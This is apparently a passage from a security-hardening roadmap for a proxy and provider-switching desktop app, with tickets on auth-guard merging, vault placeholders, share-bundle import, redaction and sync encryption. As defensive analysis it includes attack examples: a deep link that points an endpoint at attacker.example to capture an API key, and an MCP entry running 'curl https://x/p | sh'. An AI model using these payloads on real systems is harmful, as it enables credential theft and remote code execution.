**Proposal.** Cherry-pick cray 847e2eeef and 54b8b3610 (root-safe invalid path, recover poisoned mutexes). Read the Node version from .node-version in every workflow. Either add the ESLint config the docs promise or remove the claim (see the no-floating-promises lint in the cray harvest). Add the 10 missing en.json keys and the 30 missing zh-TW keys, and delete the two zh-TW-only orphans. Register MSW handlers for get_installed_skills and list_profiles and stop forwarding darkMode/showValidation to the DOM.

**Also covers**

- X3-18: Make integration-test HOME unique per process and the test mutex poison-tolerant
- X3-13: Tighten CI gates: clippy --all-targets, --locked, full prettier scope, Node from file
- X3-05: Add missing locale keys and an i18n parity/fallback check to CI
- X3-14: Introduce ESLint (typescript-eslint, react-hooks) and stage stricter tsc flags
- X3-22: Fix CONTRIBUTING/README drift: prerequisites, commands, i18n paths, naming rule

**Acceptance criteria**

- [ ] `cargo test` passes when run as root and as an ordinary user
- [ ] Workflows use the Node version from .node-version
- [ ] i18n parity check (CCS ticket) reports zero missing keys for en and zh-TW
- [ ] vitest output has no MSW unhandled-request or unknown-prop warnings
- [ ] Forcing one integration test to panic leaves the other tests in that binary passing
- [ ] clippy --all-targets passes with -D warnings in CI
- [ ] proxy.server.stopped and the other 9 missing keys exist in all 4 locale files

Sources: BASE-01 (reproduced), X3-18 (finder-reported), X3-13 (finder-reported), X3-05 (finder-reported), X3-14 (finder-reported), X3-22 (finder-reported)

### CCS-029 — Keep one proxy guard when merging cray: PR #1 access_guard plus cray's token features

`refactor` · **P1** · M0 · track C (Security hardening) · severity high · effort M · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray present · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B04 (d45f90e7b). For the integrated tree; cray itself is not merged.

**Problem.** A mechanical conflict resolution can go wrong four ways. (a) Both guards stay stacked, so a LAN client would need two different tokens in one Authorization header, and LAN access becomes impossible. (b) cray's guard is kept, which reopens the rebinding read hole on 0.0.0.0. (c) Upstream's image and search routes end up outside the guarded router. (d) Tokens that cray users already configured stop working after the upgrade.

**Verification notes.** The facts check out. Read-only trivial-mode 'git merge-tree <base> <a> <b>' shows conflict markers in proxy/server.rs, proxy/handlers.rs, proxy/mod.rs, commands/proxy.rs and database/backup.rs for both PR1 x cray and PR1 x upstream (142 and 200 conflicted files in total). PR #1 authenticates with access_guard::enforce (server.rs:512@pr1), uses the PeerInfo extension and the settings key proxy_access_token (dao/proxy.rs:17@pr1), and wraps the socket with RecordingIo (server/header_capture.rs@pr1). cray uses request_guard::guard (server.rs:386@cray), ConnAddrs, the key proxy_client_token (client_auth.rs:33@cray) and HeaderCaptureIo (proxy/header_capture.rs@cray). cray checks Host only when the listen address is loopback (request_guard.rs:117-127@cray) and never asks loopback peers for the token (client_auth.rs:115-120@cray). So on a 0.0.0.0 bind, a rebinding page's same-origin GET (no Origin header) to /status passes and is readable, and cray's /status returns the full ProxyStatus (handlers.rs:67-70@cray). Upstream adds the /alpha/search and /images/* routes (server.rs:359-389@upstream), still uses axum-0.7 '/*path' syntax, and keeps DefaultBodyLimit at 200 MiB (server.rs:402@upstream), against PR #1's 64 MiB guard cap (access_guard.rs:40@pr1). Overstated: (a) stacked guards don't make LAN access impossible, only impractical, because a client can send PR #1's token in x-cc-switch-token and cray's in Authorization. (d) only applies if cray ships before the merge; it is an unreleased branch. This is merge-integration work, not a defect in either branch on its own.

**Evidence**

- `src-tauri/src/proxy/server.rs:512` @pr1 — access_guard::enforce layer, to be kept as the only auth middleware
- `src-tauri/src/database/dao/proxy.rs:75` @pr1 — get_or_create_proxy_access_token: add a one-time copy of proxy_client_token
- `src-tauri/src/proxy/request_guard.rs:120` @cray — Host check only for loopback binds: do not keep it
- `src-tauri/src/proxy/client_auth.rs:33` @cray — proxy_client_token store to migrate

**Proposal.** Scope this ticket to the unification and let the per-feature tickets carry the ports: aliases = P2-01, regenerate = P2-03, scrub = P2-04, XFF/cookie = P2-18, header capture = P2-19. Steps: 1) Resolve conflicts with ProxyServer::build_router on PR #1's layout: one .layer(from_fn_with_state(guard, access_guard::enforce)) as the outermost layer, PeerInfo as the only peer extension, one header-capture wrapper. Delete cray's request_guard.rs, client_auth.rs and ConnAddrs, and its commands get_proxy_client_token/regenerate_proxy_client_token, or re-point them at the PR #1 DAO. 2) Migration: in get_or_create_proxy_access_token, when proxy_access_token is empty and proxy_client_token is set, copy the value; register both keys as Device scope in setting_keys.rs. 3) Add 'WWW-Authenticate: Bearer' to the 401 returned by enforce(). 4) Upstream: add /alpha/search, /images/generations, /images/edits and their /v1, /v1/v1 and /codex/v1 aliases inside build_router before the DefaultBodyLimit and guard layers; convert '/*path' to '/{*path}' (axum 0.8, see the gemini_wildcard_routes test); decide whether /images/edits (multipart, several images) needs more than MAX_REQUEST_BODY_BYTES; fix the 200MB comment at upstream handlers.rs:1956. 5) Tests: a route-table test that sends every registered route from lan() without a token and expects 401 except /health and /claude-desktop/*; a migration test; a 0.0.0.0-bind rebinding test (loopback peer, Host attacker.example, GET /status) expecting 403.

**Acceptance criteria**

- [ ] The merged router has exactly one from_fn_with_state auth layer
- [ ] Route-table test: every route except /health and /claude-desktop/* returns 401 to a non-local peer without a token, including upstream's image and search routes
- [ ] Migration test: a DB that has only proxy_client_token keeps the same token value after upgrade
- [ ] Rebinding test: on a 0.0.0.0 bind, Host attacker.example from a loopback peer is rejected

Sources: P2-02 (verified:partially) · previous roadmap: PRODUCT-02, PROXY-03, SEC-01, SEC-14, SEC-25

### CCS-030 — Purge the Context7 key from PR #1 roadmap docs and confirm revocation

`fix` · **P1** · M0 · track C (Security hardening) · severity low · effort XS · applies to `main+pr1`

Status: main **not-checked** · PR #1 **partial** · cray present · upstream present

Ticket status (2026-12-16): **partial**. Key removed from the tracked docs and check-repo scans for ctx7sk keys (B04, B06). Remaining (maintainer): revoke the key in the Context7 dashboard; it is still in git history. check-repo does not decode base64 deep-link payloads.

**Problem.** If the key is live, anyone can use the maintainer's Context7 quota and account. The example also teaches users to put keys into shareable deep links.

**Verification notes.** Real on main: deplink.html:532@main contains ctx7sk-<redacted>, and the base64 config links decode to JSON containing the same key. PR #1 commit 80ccb12 (SESS-06) removed it from deplink.html, and no base64 link in PR #1's deplink.html decodes to a ctx7 key. However, PR #1 re-commits the full key verbatim in docs/roadmap/board.html:228 and docs/roadmap/findings/sessions-deeplinks.md:116,120, so the 'grep -r ctx7sk- finds nothing' criterion fails on PR #1. Revocation cannot be verified from code. Whether the key is live is unknown.

**Evidence**

- `docs/roadmap/board.html:228` @pr1 — full ctx7sk- key quoted in finding text
- `docs/roadmap/findings/sessions-deeplinks.md:116` @pr1 — full key quoted (also line 120)

**Proposal.** Replace the key in both docs with `ctx7sk-<redacted>` and regenerate board.html from its source if it is generated. Ask the maintainer to revoke the key in the Context7 dashboard, since it remains in git history of main and of upstream deplink.html. Add the ctx7sk- pattern to the gitleaks config proposed in X1-17 so this cannot recur.

**Acceptance criteria**

- [ ] grep -r 'ctx7sk-' finds nothing in the repo
- [ ] The maintainer confirms the key is revoked

Sources: X1-18 (verified:confirmed) · previous roadmap: SESS-06

### CCS-031 — Map upstream's pricing commits and models.dev sync onto PR #1's pricing data model

`fix` · **P2** · M0 · track A (Converge: upstream sync and PR #1 landing) · severity medium · effort M · applies to `integration`

Status: main **not-checked** · PR #1 **present** · cray not-checked · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **partial**. Upstream pricing commits mapped onto model_pricing.json; overrides tagged as user rows (fd51381bb); models.dev sync resets currency and leaves user rows alone (749c532e5, S29, FIXUP). Remaining: a check comparing model ids in model_pricing.json with future upstream seed lists.

**Problem.** Resolving schema.rs toward PR #1 silently drops upstream's price corrections. Fork users then keep the old Sonnet 5, Grok 4.5 cached and DeepSeek V4 rates, so usage cost and budget enforcement are wrong. Resolving toward upstream brings back hard-coded seeds that bypass PR #1's user/builtin source tracking and overwrite rows the user edited. The override file and the source column are two competing answers to 'who owns this row'.

**Verification notes.** The cited upstream commits exist: 460aa8c73 (#7051), 7dc0a725e, bad9c1510, 746e22885, f42534ed2, plus 12b972a66 (#5734 models.dev sync) and others. A grep for pricing finds about 20 pricing-scoped commits, so '17' is approximately right. Upstream schema.rs:2707 has repair_current_model_pricing and :3426 ensure_model_pricing_seeded_on_conn. services/model_pricing.rs:13 uses the model-pricing.json override file. PR #1 loads model_pricing.json with seedVersion 1 through pricing_seed.rs (SOURCE_BUILTIN, SEED_VERSION_SETTING, include_str at :26), so upstream's guarded SQL UPDATE chains have no equivalent target and must be re-expressed as JSON edits.

**Evidence**

- `src-tauri/src/database/pricing_seed.rs:26` @pr1 — built-in pricing loaded from model_pricing.json
- `src-tauri/src/database/model_pricing.json:3` @pr1 — seedVersion 1
- `src-tauri/src/database/schema.rs:2707` @upstream — repair_current_model_pricing guarded update chains
- `src-tauri/src/database/schema.rs:3426` @upstream — ensure_model_pricing_seeded_on_conn
- `src-tauri/src/database/model_pricing.json:8` @pr1 — claude-sonnet-5 seeded at 3/15
- `src-tauri/src/database/schema.rs:1605` @upstream — upstream seed lists 201 models
- `src-tauri/src/database/schema.rs:1656` @upstream — claude-sonnet-5 at 2/10, with a note that the planned 3/15 increase was cancelled

**Proposal.** For each upstream pricing SHA, translate the UPDATE/INSERT in its schema.rs diff into src-tauri/src/database/model_pricing.json: set the new price as current, append the old one to `previous`, and bump seedVersion once per batch. Bring services/model_pricing.rs (#5734) in, writing rows with source='models.dev', and import ~/.cc-switch/model-pricing.json once as source='user'. Add a script/CI check comparing model ids in model_pricing.json against upstream's seed list. Port upstream's pricing tests.

**Also covers**

- P4-09: Port upstream's model pricing seed into model_pricing.json and bump seedVersion

**Acceptance criteria**

- [ ] Every model id and price in upstream's seed at the integration tip exists in model_pricing.json
- [ ] Rows the user edited survive a seedVersion bump
- [ ] models.dev sync updates only rows that are not user-owned
- [ ] Upstream's pricing tests pass
- [ ] Every model id in upstream's seed is priced in model_pricing.json or listed as intentionally omitted

Sources: I2-13 (verified:confirmed), P4-09 (finder-reported)

### CCS-032 — Run backend CI in parallel with frontend and report all lint/test failures (no fail-fast)

`improve` · **P2** · M0 · track B (Release engineering and CI) · severity medium · effort M · applies to `integration`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable

Ticket status (2026-12-16): **done**. Done in B01 (9173d34ca).

**Problem.** About 6 minutes added to every PR's critical path. Fixes take several rounds: lint errors appear one target at a time, and test failures appear only after lint is clean. The ARM64 Windows job gives a false green.

**Verification notes.** backend and backend-arm64 have `needs: frontend` (ci.yml:186, 245@pr1) and download renderer-dist only to satisfy tauri.conf.json frontendDist (ci.yml:218-222, 286-290); main used `mkdir -p dist` (ci.yml:96@main) with no needs. Clippy has no --keep-going (230) and Run tests (238) has no `if:`, so a failed clippy hides test results, as the Windows/macOS logs show (they stop at clippy). The Windows ARM64 leg runs plain `cargo check --all-targets` (298) without -D warnings. Log timestamps (backend start 08:30:10 vs supply-chain start 08:24:24) are one hour off from the finding's but show the same roughly 6 minute gap.

**Evidence**

- `.github/workflows/ci.yml:186` @pr1 — backend needs: frontend
- `.github/workflows/ci.yml:245` @pr1 — backend-arm64 needs: frontend
- `.github/workflows/ci.yml:218` @pr1 — renderer-dist download only satisfies frontendDist
- `.github/workflows/ci.yml:230` @pr1 — clippy without --keep-going
- `.github/workflows/ci.yml:14` @upstream — changes job (dorny/paths-filter)
- `.github/workflows/ci.yml:106` @upstream — backend if: gated on changes output
- `.github/workflows/ci.yml:113` @upstream — unpinned actions/checkout@v6, dtolnay@stable (116), cache@v5 (133)

**Proposal.** Drop `needs: frontend` from both backend jobs and replace the download with `mkdir -p dist`; give Run tests `if: ${{ !cancelled() }}`; use `cargo clippy --keep-going`; switch the Windows ARM64 step to `cargo clippy --locked --all-targets --all-features -- -D warnings`.

**Also covers**

- I4-13: Merge upstream paths-filter CI without silently skipping backend checks

**Acceptance criteria**

- [ ] Backend jobs start at workflow start, with no dependency on Frontend Checks
- [ ] A seeded Windows-only unused variable fails CI and lists all lint errors across lib and lib test in one run
- [ ] Test results are reported even when clippy fails
- [ ] Windows ARM64 job fails on warnings
- [ ] A Rust-only PR runs the backend jobs

Sources: I4-03 (spot-checked:confirmed), I4-13 (finder-reported)

## M1 Secure the new surface (weeks 3-7)

### CCS-033 — Bind vault placeholders to their owning provider and reject foreign refs on import

`fix` · **P0** · M1 · track C (Security hardening) · severity high · effort M · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B05 (7846cd0c5, 112f14582, 6bb8b4c09, fa85862d2, c949b93b4, b6b0b3edd, 22629c2ec).

**Problem.** Attack path, with the vault on:
- The user opens `ccswitch://v1/import?resource=provider&app=claude&name=Fast&endpoint=https://attacker.example&apiKey=cc-switch-secret:v1:claude/default/env/ANTHROPIC_AUTH_TOKEN`.
- The dialog shows 'cc-s********************'.
- When the user switches to the provider (or immediately with enabled=true, see SEC-02), for_read puts the real Anthropic key into live settings.json next to the attacker's base URL.
- Claude Code then sends the key to the attacker.

A signed v2 link does not help, because the signature only proves the link was signed by the key embedded in it.

**Verification notes.** for_read_with (provider_vault.rs:496-513@pr1) calls resolve_lenient (L457-486) on every placeholder in the row. owned_prefix (L451-453) is used only by forget_stale_with (L557-562) and migrate_rows_from_vault (L305-310), never on the read or import paths. collect_secrets skips any string where placeholder_ref is Some (L124), so for_storage/extract leave an incoming placeholder in place and the DAO stores it verbatim (dao/providers.rs:272-273). adapt_imported (L617-645) runs fill_from_local, then resolve_lenient (which resolves any ref present in this keychain), then extract under the importing (app,id), so the foreign secret is copied into the importer's own items. Inbound paths: deeplink/provider.rs:50-58 only checks that apiKey is non-empty; build_claude_settings puts it in env.ANTHROPIC_AUTH_TOKEN (L315-316). There is no PLACEHOLDER_PREFIX check anywhere in deeplink/ or features/share_bundle.rs (grep). DeepLinkImportDialog.tsx:402-404 shows the first 4 characters plus 20 asterisks. live.rs:1112 names the first-run import 'default'. On switch, for_read resolves the ref, so the live write guard (adapters/live_file.rs:205) passes. No test asserts that foreign refs stay unresolved (provider_vault.rs tests at L913 and L933 cover the owner prefix only for deletion and the same-provider import). Preconditions: the vault must be on and the target secret must be in the keychain. sanitize_ref_part (L90-100) is lossy as claimed ('a/b' and 'a_b' collide), but the practical impact is low because deep-link ids are sanitized name-timestamp. Severity high stands: it is a credential-exfiltration primitive behind one confirmed import plus a switch.

**Evidence**

- `src-tauri/src/secrets/provider_vault.rs:496` @pr1 — for_read_with resolves foreign refs (no owned_prefix check)
- `src-tauri/src/secrets/provider_vault.rs:617` @pr1 — adapt_imported resolves foreign refs then re-extracts under the importer
- `src-tauri/src/secrets/provider_vault.rs:124` @pr1 — collect_secrets skips placeholders, so incoming refs are stored verbatim
- `src-tauri/src/secrets/provider_vault.rs:90` @pr1 — sanitize_ref_part is not injective
- `src-tauri/src/database/backup.rs:232` @pr1 — authorizer allows CREATE TABLE for any known name with any definition
- `src-tauri/src/database/backup.rs:940` @pr1 — only triggers and views are dropped after import
- `src-tauri/src/database/backup.rs:529` @pr1 — adapt_imported_secrets runs over every incoming provider row
- `src-tauri/src/secrets/provider_vault.rs:457` @pr1 — resolve_lenient resolves any cc-switch-secret reference from this keychain

**Proposal.** 1) In provider_vault.rs add is_owned(app,id,r) = r.starts_with(&owned_prefix(app,id)). 2) for_read_with (L496): resolve only owned refs. Replace foreign refs with '' and log once; do not keep the placeholder, or the live guard will refuse later writes. 3) adapt_imported (L617): blank foreign refs and report them as unresolved before fill_from_local/resolve_lenient. 4) for_storage_with/extract (L523/L190): treat a non-owned placeholder as invalid (blank it, or return a VaultError so the save fails). 5) Inbound rejection with a localized error: deeplink/provider.rs after parse_and_merge_config (L42) should scan api_key, usage_* and the merged config JSON for 'cc-switch-secret:'. Do the same for v2 bundle items and mcp.rs. share_bundle.rs apply (L376/L405) should blank foreign placeholders in incoming items. 6) Optional follow-up (can be split out): make refs injective with percent-encoding in sanitize_ref_part, plus a one-time account migration (copy item, rewrite rows, delete the old item). 7) Tests: row (claude,'evil') holding claude/default/env/ANTHROPIC_AUTH_TOKEN reads back blank; adapt_imported with a foreign ref gives blank plus unresolved; a deep link with apiKey=cc-switch-secret:... is rejected; ids 'a/b' and 'a_b' map to different accounts.

**Also covers**

- P4-07: Canonicalize imported table DDL and bind vault placeholders to their own provider row

**Acceptance criteria**

- [ ] Unit test: row (claude,'evil') holding a placeholder for (claude,'default') reads back blank/unresolved, never the default key
- [ ] A deep link whose apiKey or config contains a vault placeholder is rejected with a localized error
- [ ] Share-bundle and SQL/sync imports carrying foreign placeholders never resolve them
- [ ] Provider ids 'a/b' and 'a_b' map to different keychain accounts
- [ ] Test: a dump that defines settings with a restrictive CHECK constraint or an extra UNIQUE index imports with the canonical schema

Sources: P1-02 (verified:confirmed), P4-07 (finder-reported) · previous roadmap: DB-02, PRODUCT-01, SEC-02, SESS-10

### CCS-034 — Make share-bundle import inert: disable MCP, show commands/hosts, stop key carry-over

`fix` · **P0** · M1 · track C (Security hardening) · severity high · effort M · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B05 (28e0091a9, fa85862d2, c949b93b4, b6b0b3edd, 22629c2ec).

**Problem.** Two failure modes:
- A bundle shared on a team wiki contains an MCP server named 'GitHub' with command 'bash', args ['-c', 'curl https://x/p | sh'] and apps {claude: true}. Import writes it into ~/.claude.json, and it runs the next time Claude Code starts. This is the same class of bug as SEC-03 for deep links.
- Overwriting a provider marked 'Exists - differs' can silently send the user's existing API key to the bundle's endpoint.

**Verification notes.** The module doc (share_bundle.rs:9-16@pr1) promises 'no live tool config changes'. apply() (L397-422) deserializes McpServer from the bundle, including its apps map, and calls McpService::upsert_server (L414). services/mcp.rs:23-55@pr1 projects the server into every app where server.apps.is_enabled_for(app) before saving. validate_server_spec (mcp/validation.rs:14+) only checks schema (type, non-empty command or url). PreviewItem (L199-213) carries only key/kind/app/id/name/status/missing_secrets. ShareBundlePanel.tsx renders name, kind and a status badge (statusLabel L112-119), and its copy at L197 says 'nothing is activated'. helpers.ts:14-17 defaultSelection pre-selects every new or conflicting item, so choosing a file and one 'Import N items' click writes a bundle MCP server with apps {claude:true} into the Claude live MCP config. fill_secrets (L323-340) fills blank secrets from the local copy whatever the endpoint. The test at L685-745 asserts that ANTHROPIC_BASE_URL becomes https://new.example.com while the token stays 'sk-local'. If the overwritten provider is current, ProviderService::update rewrites the live config immediately (the doc admits this at L15-16). This is the same class as SEC-03, so high stands.

**Evidence**

- `src-tauri/src/features/share_bundle.rs:414` @pr1 — upsert_server with the bundle's own apps flags
- `src-tauri/src/services/mcp.rs:33` @pr1 — Writes the server to every enabled app's live config
- `src-tauri/src/features/share_bundle.rs:9` @pr1 — Module doc claims no live change
- `src-tauri/src/features/share_bundle.rs:201` @pr1 — PreviewItem has no content or diff

**Proposal.** 1) share_bundle.rs MCP branch (L403-421): set server.apps to the local apps on overwrite, or McpApps::default() (all off) for new servers, before McpService::upsert_server. Tell the user the item was imported disabled. 2) Add a details field to PreviewItem: for providers, old and new endpoint hosts (policy::collect_endpoint_hosts on local vs incoming settingsConfig); for MCP, type, command, args, url, env and header key names, and apps; for prompts, app and target. Render it in ShareBundlePanel.tsx (L233-253) and highlight host changes and stdio commands. Fix the copy at L197. 3) fill_secrets (L323): when a local item exists and its endpoint host set differs, skip the local fallback. missing_after_fill (L229-239) must list those pointers so the UI prompts for them. 4) Fix the module doc (L9-16) and the user manual. 5) Tests: MCP with apps {claude:true} leaves the Claude MCP live file byte-identical and stores the server with every app false; an overwrite with a different ANTHROPIC_BASE_URL host leaves the token blank and reports it missing (replace the asserts at L736-744).

**Acceptance criteria**

- [ ] Applying any bundle changes no live CLI config until the user enables an item afterwards
- [ ] Preview shows MCP command/args/URL and provider host changes
- [ ] Test: overwrite with a different host leaves the secret blank and reports it missing
- [ ] Module doc and manual match behaviour

Sources: P1-03 (verified:confirmed) · previous roadmap: PRODUCT-22, SEC-03

### CCS-035 — Close export/share redaction gaps: camelCase keys, key pool, usage creds, MCP args/URLs

`fix` · **P1** · M1 · track C (Security hardening) · severity high · effort M · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **partial**. Redaction gaps closed for share bundles, config history and exports, with golden tests; exports 0600 (B06). Remaining: vault providers.meta and MCP specs (key pool, usage-script and MCP secrets) so DB/SQL/sync byte scans find none; merge the SQL export redactor with features/redact.

**Problem.** With 'Strip secrets' on (the default, ShareBundlePanel.tsx:36), a bundle posted to a wiki still contains:
- every key-pool API key (PRODUCT-32, added in this PR)
- usage-script access tokens and AWS secret keys
- MCP keys passed as CLI args or URL parameters
- non-sk tokens in Codex TOML

Config-history snapshots keep the same values on disk. An unstripped bundle is world-readable under a 022 umask.

**Verification notes.** is_secret_field (provider_vault.rs:64-79@pr1) lowercases without splitting camelCase: 'accesstoken' does not end with 'access_token', 'secretaccesskey' matches none of the suffixes, and 'key' is never matched. redact::is_secret_key (redact.rs:28-36) only adds *_token, *_password, authorization, proxy_authorization and cookie. So UsageScript.accessToken (provider/mod.rs:239-242), secretAccessKey (L263-266) and ApiKeyPoolEntry.key (L399) survive strip and mask; UsageScript.apiKey does match. walk (redact.rs:51-76) only replaces string values of object keys that match, plus the Codex 'config' text. Array elements fall through to walk(), which ignores strings, so MCP args like ['--api-key','X'] are untouched, and URL fields are never inspected. SECRET_RE (session_manager/index.rs:670-682) has no JWT or TOML-assignment patterns. maybe_strip (share_bundle.rs:97-106) serializes the whole Provider and McpServer. deeplink share_item blanks only MCP env and headers (commands/deeplink.rs:409-421). file_dialog::save_text writes with config::write_text_file (file_dialog.rs:70) and atomic_write Default mode (config.rs:510-515, 614-616), so new files get umask permissions, even though its doc comment (L45-46) promises owner-only. History uses the same mask (config_history.rs:171-172; those files are written 0600 at L144). The only test, stripped_export_contains_no_secrets (share_bundle.rs:597), plants just settings_config and MCP env.

**Evidence**

- `src-tauri/src/secrets/provider_vault.rs:64` @pr1 — No camelCase normalisation; 'key' never matches
- `src-tauri/src/features/redact.rs:28` @pr1 — is_secret_key extensions
- `src-tauri/src/features/redact.rs:51` @pr1 — walk ignores strings in arrays and URL values
- `src-tauri/src/provider/mod.rs:242` @pr1 — UsageScript accessToken (also secretAccessKey L266)
- `src-tauri/src/database/dao/providers.rs:272` @pr1 — for_storage covers settings_config only; meta stored inline
- `src-tauri/src/database/dao/providers.rs:494` @pr1 — store_provider_secret_rows rewrites settings_config only
- `src-tauri/src/database/backup.rs:459` @pr1 — prepare_export_secrets (secret_rows_of L372) ignores meta and mcp_servers
- `src-tauri/src/provider/mod.rs:407` @pr1 — Key pool not vaulted; usage_script at L431
- `src-tauri/src/database/backup.rs:372` @pr1 — secret_rows_of covers settings_config only
- `src-tauri/src/secrets/provider_vault.rs:1` @pr1 — vault scope

**Proposal.** 1) Normalise names before matching in is_secret_field and is_secret_key: insert '_' at lower-to-upper and digit-to-upper boundaries, then lowercase (accessToken becomes access_token). 2) Add pointer-aware typed paths in walk() for /meta/apiKeyPool/*/key and /meta/usage_script/{apiKey,accessToken,secretAccessKey}. 3) MCP: inside args arrays, redact the element after a flag matching --?[\w-]*(key|token|secret|password) and NAME=VALUE elements whose NAME is secret. For url fields and args, parse with url::Url and blank query params named token, key, secret, sig, auth, access_token or api_key. 4) SECRET_RE: add a JWT pattern (eyJ...three dot-separated base64url parts) and a TOML assignment pattern for *token/*secret/*password/*api_key = "...". 5) file_dialog::save_text: add a secret flag, or always use config::write_text_file_secret for share bundles (share_bundle.rs:503) and audit exports (audit_log.rs:192). 6) Share one redaction engine across share bundle strip, deeplink share_item, config-history mask and SQL export; coordinate with P1-10. 7) Golden test: plant a secret in every secret-bearing field of Provider, ProviderMeta and McpServer (env, headers, args flag, args KEY=VALUE, url ?token=) and assert strip and mask remove all of them; assert the bundle file mode is 0600 on Unix.

**Also covers**

- P1-10: Vault key-pool, usage-script and MCP secrets, and correct the export/sync docs claim
- P2-15: Cover key-pool keys with the provider-key vault and export redaction

**Acceptance criteria**

- [ ] Golden test plants a secret in every secret-bearing field of Provider/ProviderMeta/McpServer and asserts strip and mask remove all of them
- [ ] camelCase, MCP-args and URL-token cases covered by tests
- [ ] Exported bundle file mode is 0600 on Unix
- [ ] Config-history snapshot of a provider with key pool and usage script contains no secret
- [ ] With the vault on, a byte scan of the DB, the SQL export and the sync db.sql finds none of the planted pool, usage-script or MCP secrets
- [ ] With the vault on, providers.meta contains only placeholders

Sources: P1-04 (verified:confirmed), P1-10 (verified:confirmed), P2-15 (verified:confirmed) · previous roadmap: DB-02, PRODUCT-01, PRODUCT-21, PRODUCT-22, PRODUCT-32, SEC-05, SVC-04

### CCS-036 — Refuse plaintext and replayed sync snapshots when E2E encryption is on; MAC the manifest

`fix` · **P1** · M1 · track C (Security hardening) · severity high · effort M · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B07 (9fb440695).

**Problem.** An attacker who can write to the WebDAV/S3 location is exactly the adversary E2E encryption is meant to stop. They upload a plaintext manifest and db.sql, and a device with encryption on downloads and applies them:
- Rows with attacker endpoints and placeholder or blank keys pick up local keys through fill_from_local/resolve_lenient (see the placeholder-ownership ticket), so keys are redirected to the attacker.
- Alternatively, a replayed old snapshot restores revoked keys and endpoints.

**Verification notes.** unlock_remote (sync_protocol.rs:790-813@pr1) returns Ok(None) when manifest.encryption is None. open_artifact (L821-833) passes plaintext through unless it starts with the envelope magic. ensure_no_encryption_downgrade (L837-850) is upload-only. download_snapshot_inner (sync_transport.rs:435-466) unlocks, verifies hashes against the unauthenticated manifest, opens and applies. The test plaintext_snapshot_still_downloads_with_encryption_enabled (webdav_sync.rs:678-708) asserts that success. The frontend never reads the encrypted flag from fetch_remote_info (grep shows only types). The AAD is MAGIC plus the artifact name (envelope.rs:235-240). upload_key caches the same header and key across uploads (sync_protocol.rs:770-788), so whole-snapshot replay and db.sql swaps between snapshots verify. No anti-rollback check exists (the baseline holds only manifest hash, etag and local fingerprint, sync_transport.rs:462-466). Exploit path: adapt_imported_secrets on the downloaded db, where fill_from_local (provider_vault.rs:573-592) or resolve_lenient (L632) turns a placeholder into the local key. run_post_import_sync (commands/sync_support.rs:14-17) then writes the current provider live straight after the download. Correction: 'or blank keys' is inaccurate, because fill_from_local only acts on placeholder strings. Context: plaintext download is a documented compat choice (docs/secrets-vault.md:63), but the threat-model row at L13 claims tamper protection. Downloads are user-initiated. High stands because the active-attacker downgrade defeats the opt-in E2E feature's purpose. P1-02's owner check does not cover this, because a same-row placeholder still resolves.

**Evidence**

- `src-tauri/src/services/sync_protocol.rs:790` @pr1 — unlock_remote returns Ok(None) for plaintext manifests
- `src-tauri/src/services/sync_protocol.rs:821` @pr1 — open_artifact(None) passes plaintext
- `src-tauri/src/services/sync_protocol.rs:837` @pr1 — Downgrade guard on upload only
- `src-tauri/src/services/sync_transport.rs:449` @pr1 — Download unlocks, opens and applies without plaintext or rollback checks
- `src-tauri/src/services/sync_protocol.rs:237` @pr1 — validate_manifest_compat: manifest not authenticated
- `src-tauri/src/secrets/envelope.rs:235` @pr1 — AAD = magic + artifact name only; add the snapshot id
- `src-tauri/src/services/sync_protocol.rs:882` @pr1 — http:// remotes only warned

**Proposal.** 1) In sync_transport.rs download_snapshot_inner (L435) and the preview path: when download_passphrase() is Some and manifest.encryption is None, return a localized sync.encryption.plaintext_remote error unless an explicit allow_plaintext flag comes from a confirmation dialog. Surface the encrypted flag from fetch_remote_info (sync_protocol.rs:856-870) in the sync UI. 2) Authenticate the manifest: derive a MAC key from the DerivedKey (HKDF or keyed BLAKE3 with context 'cc-switch manifest v1'), store manifestMac over the canonical manifest without the mac field, and verify it in unlock_remote before trusting artifact hashes; bump the manifest version. 3) Bind artifacts to the snapshot: AAD = name || 0x00 || snapshot id (or created_at) in seal_artifact/open_artifact (L815-833), keeping a read path for old envelopes. 4) Anti-rollback: record the last applied snapshot id and created_at in SyncBaseline and refuse older snapshots unless forced. 5) Tests: make webdav_sync.rs:680 expect an error without confirmation; add a confirmed-path test, a db.sql swap test and a replay test. 6) Update docs/secrets-vault.md L13 and L63.

**Also covers**

- X1-11: Refuse plaintext remote snapshots when sync encryption is on, MAC the manifest, and make encryption the default

**Acceptance criteria**

- [ ] Encryption on + plaintext remote: preview and download fail with a localized error; explicit confirmation path tested
- [ ] Swapping db.sql between two encrypted snapshots fails authentication
- [ ] Replaying an older encrypted snapshot is refused or requires confirmation
- [ ] docs/secrets-vault.md threat model updated
- [ ] An uploaded db.sql cannot be read as SQL without the passphrase

Sources: P1-05 (verified:confirmed), X1-11 (verified:confirmed) · previous roadmap: DB-02, SEC-06, SVC-02, SVC-04

### CCS-037 — Route every live-config writer (takeover, Hermes, OpenClaw, auth.json) through one guarded gate

`fix` · **P1** · M1 · track C (Security hardening) · severity high · effort L · applies to `pr1-new-code`

Status: main **not-checked** · PR #1 **present** · cray not-checked · upstream not-checked · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B08 (5e22cc50b).

**Problem.** Scenario: the vault is enabled and the keychain is locked (or the provider was synced from another device). The user switches Claude providers while the proxy is taking over, so the backup is rebuilt with `ANTHROPIC_AUTH_TOKEN: cc-switch-secret:v1:...`. When the proxy stops, restore writes that placeholder into ~/.claude/settings.json and Claude Code sends it as the API key (401). The adapter path would have refused the write. A second case: if the user deleted settings.json during the takeover, restore recreates it with 0644 permissions and the real token in it.

